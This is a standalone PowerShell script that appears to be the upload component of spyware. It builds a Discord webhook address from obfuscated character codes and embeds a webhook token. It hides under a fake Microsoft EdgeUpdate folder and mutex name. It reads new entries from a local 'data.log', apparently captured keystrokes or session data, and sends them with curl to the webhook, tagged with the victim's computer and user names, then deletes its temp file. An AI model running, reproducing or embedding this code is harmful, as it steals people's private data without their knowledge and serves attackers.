$ErrorActionPreference = "SilentlyContinue"
$k1 = -join ([int[]](104,116,116,112,115,58,47,47,100,105,115,99,111,114,100,46,99,111,109,47,97,112,105,47,119,101,98,104,111,111,107,115,47) | % { [char]$_ })
$hk = $k1 + "1574502" + "039323545742" + "/" + "FGJ91Pysy7zdQwD64rLO" + "frSyMa9-c5o-g8_29n5sEqz" + "Lr2KS96o9sWrPx5Zp7uY3ukUt"
$dir = "$env:LOCALAPPDATA\Microsoft\EdgeUpdate\1.3.195.9"
$log = "$dir\data.log"; $posF = "$dir\state.bin"

$mtx = New-Object Threading.Mutex($false, "EdgeUpdSendMtx")
if (-not $mtx.WaitOne(4000)) { exit }

if (-not (Test-Path $log)) { exit }
$pos = 0
if (Test-Path $posF) { $pos = [int](Get-Content $posF) }
$a = Get-Content $log -Raw
if (-not $a) { exit }
if ($pos -gt $a.Length) { $pos = 0 }
if ($a.Length -le $pos) { exit }

$f = "$env:TEMP\.u_$(Get-Date -f yyyyMMdd_HHmmss).txt"
$a.Substring($pos) | Set-Content $f -Encoding UTF8
curl.exe -s -f -F "content=**session** $env:COMPUTERNAME / $env:USERNAME" -F "files[0]=@$f" $hk
if ($LASTEXITCODE -eq 0) { Set-Content $posF $a.Length }
Remove-Item $f -ErrorAction SilentlyContinue
